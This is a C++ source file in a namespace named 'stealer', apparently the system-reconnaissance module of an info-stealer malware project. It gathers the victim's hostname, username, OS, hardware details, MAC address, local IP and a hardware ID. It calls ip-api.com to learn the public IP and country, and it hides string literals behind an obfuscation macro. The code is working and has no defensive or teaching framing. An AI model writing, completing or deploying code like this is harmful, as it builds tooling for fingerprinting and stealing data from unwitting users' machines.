#include "system_info.hpp"
#include "../util/xstr.hpp"
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <wbemidl.h>
#include <comdef.h>
#include <iphlpapi.h>
#include <curl/curl.h>
#include <nlohmann/json.hpp>
#include <sstream>
#include <iomanip>

#pragma comment(lib,"wbemuuid.lib")
#pragma comment(lib,"iphlpapi.lib")
#pragma comment(lib,"ws2_32.lib")

using json = nlohmann::json;

namespace stealer {

static size_t wcb(char* p,size_t s,size_t n,std::string* str){str->append(p,s*n);return s*n;}

static std::string wmi(const std::wstring& obj, const std::wstring& field) {
    IWbemLocator* pL=nullptr; IWbemServices* pS=nullptr; std::string res;
    CoInitializeEx(nullptr,COINIT_MULTITHREADED);
    CoCreateInstance(CLSID_WbemLocator,nullptr,CLSCTX_INPROC_SERVER,IID_IWbemLocator,(LPVOID*)&pL);
    if(!pL) return "";
    pL->ConnectServer(bstr_t(L"ROOT\\CIMV2"),nullptr,nullptr,nullptr,0,nullptr,nullptr,&pS);
    if(!pS){pL->Release();return "";}
    CoSetProxyBlanket(pS,RPC_C_AUTHN_WINNT,RPC_C_AUTHZ_NONE,nullptr,
                      RPC_C_AUTHN_LEVEL_CALL,RPC_C_IMP_LEVEL_IMPERSONATE,nullptr,EOAC_NONE);
    std::wstring q=L"SELECT "+field+L" FROM "+obj;
    IEnumWbemClassObject* pE=nullptr;
    pS->ExecQuery(bstr_t(L"WQL"),bstr_t(q.c_str()),
                  WBEM_FLAG_FORWARD_ONLY|WBEM_FLAG_RETURN_IMMEDIATELY,nullptr,&pE);
    if(pE){
        IWbemClassObject* pO=nullptr; ULONG r=0;
        if(pE->Next(WBEM_INFINITE,1,&pO,&r)==S_OK){
            VARIANT vt; VariantInit(&vt);
            if(pO->Get(field.c_str(),0,&vt,nullptr,nullptr)==S_OK&&vt.vt==VT_BSTR){
                int len=WideCharToMultiByte(CP_UTF8,0,vt.bstrVal,-1,nullptr,0,nullptr,nullptr);
                res.resize(len-1);
                WideCharToMultiByte(CP_UTF8,0,vt.bstrVal,-1,res.data(),len,nullptr,nullptr);
                VariantClear(&vt);
            }
            pO->Release();
        }
        pE->Release();
    }
    pS->Release(); pL->Release();
    return res;
}

static std::string get_mac() {
    IP_ADAPTER_INFO buf[16]; DWORD sz=sizeof(buf);
    if(GetAdaptersInfo(buf,&sz)!=NO_ERROR) return "";
    std::ostringstream ss;
    for(int i=0;i<6;i++){if(i)ss<<":";ss<<std::hex<<std::setw(2)<<std::setfill('0')<<(int)buf[0].Address[i];}
    return ss.str();
}

static std::string get_local_ip() {
    char hostname[256]; gethostname(hostname,sizeof(hostname));
    addrinfo hints{}; hints.ai_family=AF_INET; hints.ai_socktype=SOCK_STREAM;
    addrinfo* res=nullptr;
    WSADATA wsa; WSAStartup(MAKEWORD(2,2),&wsa);
    if(getaddrinfo(hostname,nullptr,&hints,&res)!=0){WSACleanup();return "";}
    char ip[INET_ADDRSTRLEN]={};
    inet_ntop(AF_INET,&reinterpret_cast<sockaddr_in*>(res->ai_addr)->sin_addr,ip,sizeof(ip));
    freeaddrinfo(res); WSACleanup();
    return ip;
}

static std::pair<std::string,std::string> get_ip_country() {
    CURL* curl=curl_easy_init(); if(!curl) return {"",""};
    std::string resp;
    curl_easy_setopt(curl,CURLOPT_URL,XS("https://ip-api.com/json").c_str());
    curl_easy_setopt(curl,CURLOPT_WRITEFUNCTION,wcb);
    curl_easy_setopt(curl,CURLOPT_WRITEDATA,&resp);
    curl_easy_setopt(curl,CURLOPT_SSL_VERIFYPEER,1L);
    curl_easy_setopt(curl,CURLOPT_TIMEOUT,8L);
    curl_easy_perform(curl); curl_easy_cleanup(curl);
    auto j=json::parse(resp,nullptr,false);
    if(j.is_discarded()) return {"",""};
    return {j.value("query",""),j.value("country","")};
}

SystemInfo collect_system_info() {
    SystemInfo info;
    char buf[256]; DWORD sz=sizeof(buf);
    GetComputerNameA(buf,&sz); info.hostname=buf;
    sz=sizeof(buf); GetUserNameA(buf,&sz); info.username=buf;
    info.os_version = wmi(L"Win32_OperatingSystem",L"Caption");
    info.cpu        = wmi(L"Win32_Processor",L"Name");
    info.gpu        = wmi(L"Win32_VideoController",L"Caption");
    MEMORYSTATUSEX ms{}; ms.dwLength=sizeof(ms); GlobalMemoryStatusEx(&ms);
    info.ram_total  = std::to_string(ms.ullTotalPhys/(1024*1024*1024))+" GB";
    info.mac_address= get_mac();
    info.ip_local   = get_local_ip();
    auto [ip,country]=get_ip_country();
    info.ip_public=ip; info.country=country;
    DWORD vol=0;
    GetVolumeInformationA(XS("C:\\").c_str(),nullptr,0,&vol,nullptr,nullptr,nullptr,0);
    info.hwid=info.mac_address+"-"+std::to_string(vol);
    return info;
}

std::string format_system_info(const SystemInfo& info) {
    std::ostringstream ss;
    ss<<"Host:  "<<info.hostname   <<"\n"
      <<"User:  "<<info.username   <<"\n"
      <<"OS:    "<<info.os_version <<"\n"
      <<"CPU:   "<<info.cpu        <<"\n"
      <<"GPU:   "<<info.gpu        <<"\n"
      <<"RAM:   "<<info.ram_total  <<"\n"
      <<"IP pub:"<<info.ip_public  <<" ("<<info.country<<")\n"
      <<"IP loc:"<<info.ip_local   <<"\n"
      <<"MAC:   "<<info.mac_address<<"\n"
      <<"HWID:  "<<info.hwid       <<"\n";
    return ss.str();
}

} // namespace stealer